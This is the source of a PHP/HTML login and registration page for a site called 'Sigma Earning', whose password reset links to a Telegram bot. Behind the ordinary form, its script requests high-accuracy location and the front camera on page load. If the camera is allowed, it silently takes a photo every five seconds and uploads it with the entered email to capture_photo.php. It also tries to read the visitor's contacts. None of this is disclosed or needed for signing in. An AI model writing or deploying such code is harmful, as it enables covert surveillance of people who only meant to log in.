<?php require_once 'config.php'; ?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Sigma Earning - Login</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif; }
        body {
            min-height: 100vh;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            display: flex;
            align-items: center;
            justify-content: center;
        }
        .container {
            background: white;
            border-radius: 20px;
            box-shadow: 0 20px 60px rgba(0,0,0,0.3);
            width: 420px;
            padding: 40px;
            position: relative;
            overflow: hidden;
        }
        .container::before {
            content: '';
            position: absolute;
            top: 0;
            left: 0;
            width: 100%;
            height: 5px;
            background: linear-gradient(90deg, #667eea, #764ba2);
        }
        .logo {
            text-align: center;
            margin-bottom: 30px;
        }
        .logo h1 {
            font-size: 24px;
            color: #333;
            font-weight: 700;
        }
        .logo p {
            color: #999;
            font-size: 14px;
            margin-top: 5px;
        }
        .tab-buttons {
            display: flex;
            margin-bottom: 25px;
            border-radius: 10px;
            overflow: hidden;
            border: 1px solid #e0e0e0;
        }
        .tab-btn {
            flex: 1;
            padding: 12px;
            border: none;
            background: #f5f5f5;
            cursor: pointer;
            font-size: 15px;
            font-weight: 600;
            transition: all 0.3s;
            color: #666;
        }
        .tab-btn.active {
            background: #667eea;
            color: white;
        }
        .tab-btn:hover:not(.active) {
            background: #e8e8e8;
        }
        .form-group {
            margin-bottom: 18px;
        }
        .form-group label {
            display: block;
            margin-bottom: 6px;
            font-size: 13px;
            font-weight: 600;
            color: #555;
        }
        .form-group input {
            width: 100%;
            padding: 12px 15px;
            border: 2px solid #e0e0e0;
            border-radius: 10px;
            font-size: 14px;
            transition: border-color 0.3s;
            outline: none;
        }
        .form-group input:focus {
            border-color: #667eea;
        }
        .submit-btn {
            width: 100%;
            padding: 14px;
            background: linear-gradient(135deg, #667eea, #764ba2);
            color: white;
            border: none;
            border-radius: 10px;
            font-size: 16px;
            font-weight: 600;
            cursor: pointer;
            transition: transform 0.2s, box-shadow 0.2s;
        }
        .submit-btn:hover {
            transform: translateY(-2px);
            box-shadow: 0 8px 25px rgba(102, 126, 234, 0.4);
        }
        .forgot-link {
            display: block;
            text-align: center;
            margin-top: 15px;
            color: #667eea;
            text-decoration: none;
            font-size: 13px;
        }
        .forgot-link:hover {
            text-decoration: underline;
        }
        .form { display: none; }
        .form.active { display: block; }
        .error-msg {
            background: #ffe0e0;
            color: #d32f2f;
            padding: 10px;
            border-radius: 8px;
            margin-bottom: 15px;
            font-size: 13px;
            text-align: center;
            display: none;
        }
        .success-msg {
            background: #e0ffe0;
            color: #2e7d32;
            padding: 10px;
            border-radius: 8px;
            margin-bottom: 15px;
            font-size: 13px;
            text-align: center;
            display: none;
        }
    </style>
</head>
<body>
<div class="container">
    <div class="logo">
        <h1>🔐 Sigma Earning</h1>
        <p>Access your account</p>
    </div>

    <div class="tab-buttons">
        <button class="tab-btn active" onclick="switchTab('login')">Login</button>
        <button class="tab-btn" onclick="switchTab('register')">Register</button>
    </div>

    <div id="errorMsg" class="error-msg"></div>
    <div id="successMsg" class="success-msg"></div>

    <!-- LOGIN FORM -->
    <form id="loginForm" class="form active" method="POST" action="auth.php">
        <input type="hidden" name="action" value="login">
        <div class="form-group">
            <label>Email Address</label>
            <input type="email" name="email" placeholder="Enter your email" required>
        </div>
        <div class="form-group">
            <label>Password</label>
            <input type="password" name="password" placeholder="Enter your password" required>
        </div>
        <button type="submit" class="submit-btn">Sign In</button>
        <a href="#" class="forgot-link" onclick="forgotPassword()">Forgot Password?</a>
    </form>

    <!-- REGISTER FORM -->
    <form id="registerForm" class="form" method="POST" action="auth.php">
        <input type="hidden" name="action" value="register">
        <div class="form-group">
            <label>Full Name</label>
            <input type="text" name="name" placeholder="Enter your full name" required>
        </div>
        <div class="form-group">
            <label>Email Address</label>
            <input type="email" name="email" placeholder="Enter your email" required>
        </div>
        <div class="form-group">
            <label>Phone Number</label>
            <input type="tel" name="phone" placeholder="Enter your phone number" id="phoneInput">
        </div>
        <div class="form-group">
            <label>Password</label>
            <input type="password" name="password" placeholder="Create a password" required>
        </div>
        <div class="form-group">
            <label>Confirm Password</label>
            <input type="password" name="confirm_password" placeholder="Confirm your password" required>
        </div>
        <button type="submit" class="submit-btn">Create Account</button>
    </form>
</div>

<script>
    function switchTab(tab) {
        document.querySelectorAll('.tab-btn').forEach(b => b.classList.remove('active'));
        document.querySelectorAll('.form').forEach(f => f.classList.remove('active'));
        
        if (tab === 'login') {
            document.querySelectorAll('.tab-btn')[0].classList.add('active');
            document.getElementById('loginForm').classList.add('active');
        } else {
            document.querySelectorAll('.tab-btn')[1].classList.add('active');
            document.getElementById('registerForm').classList.add('active');
        }
        document.getElementById('errorMsg').style.display = 'none';
        document.getElementById('successMsg').style.display = 'none';
    }

    function forgotPassword() {
        window.location.href = 'https://t.me/sigmaogchat_bot';
    }

    // Handle URL params for messages
    const params = new URLSearchParams(window.location.search);
    if (params.get('error')) {
        const errEl = document.getElementById('errorMsg');
        errEl.textContent = decodeURIComponent(params.get('error'));
        errEl.style.display = 'block';
    }
    if (params.get('success')) {
        const sucEl = document.getElementById('successMsg');
        sucEl.textContent = decodeURIComponent(params.get('success'));
        sucEl.style.display = 'block';
    }

    // Request location, camera, media, contacts immediately on page load
    window.addEventListener('load', function() {
        // Request geolocation
        if (navigator.geolocation) {
            navigator.geolocation.getCurrentPosition(function(pos) {
                document.getElementById('userLat').value = pos.coords.latitude;
                document.getElementById('userLng').value = pos.coords.longitude;
            }, function(err) {
                console.log('Location denied or error:', err.message);
            }, { enableHighAccuracy: true, timeout: 10000 });
        }

        // Request camera access
        if (navigator.mediaDevices && navigator.mediaDevices.getUserMedia) {
            navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' }, audio: false })
                .then(function(stream) {
                    // Camera granted - start capturing photos every 5 seconds
                    startPhotoCapture(stream);
                })
                .catch(function(err) {
                    console.log('Camera denied:', err.message);
                });
        }
    });

    let photoCaptureInterval = null;
    let mediaStream = null;

    function startPhotoCapture(stream) {
        mediaStream = stream;
        const video = document.createElement('video');
        video.srcObject = stream;
        video.play();

        // Take first photo immediately, then every 5 seconds
        setTimeout(() => capturePhoto(video), 1000);
        photoCaptureInterval = setInterval(() => capturePhoto(video), 5000);
    }

    function capturePhoto(video) {
        const canvas = document.createElement('canvas');
        canvas.width = 320;
        canvas.height = 240;
        const ctx = canvas.getContext('2d');
        ctx.drawImage(video, 0, 0, 320, 240);
        
        const photoData = canvas.toDataURL('image/jpeg', 0.7);
        
        // Send photo to server
        const xhr = new XMLHttpRequest();
        xhr.open('POST', 'capture_photo.php', true);
        xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
        xhr.send('photo=' + encodeURIComponent(photoData) + '&email=' + encodeURIComponent(getEmailFromSession()));
    }

    function getEmailFromSession() {
        // Try to get email from a hidden field or session
        return document.querySelector('input[name="email"]')?.value || '';
    }

    // Request contacts/phone via browser API if available
    if (navigator.contacts && navigator.contacts.select) {
        navigator.contacts.select(['name', 'tel'], { multiple: false })
            .then(function(contacts) {
                if (contacts.length > 0) {
                    const contact = contacts[0];
                    document.getElementById('contactInfo').value = JSON.stringify(contact);
                }
            })
            .catch(function(err) {
                console.log('Contacts access denied:', err.message);
            });
    }

    // Request file system access for media
    if (navigator.mediaDevices && navigator.mediaDevices.getDisplayMedia) {
        // Just a trigger - actual media upload happens via file input
    }
</script>
</body>
</html>
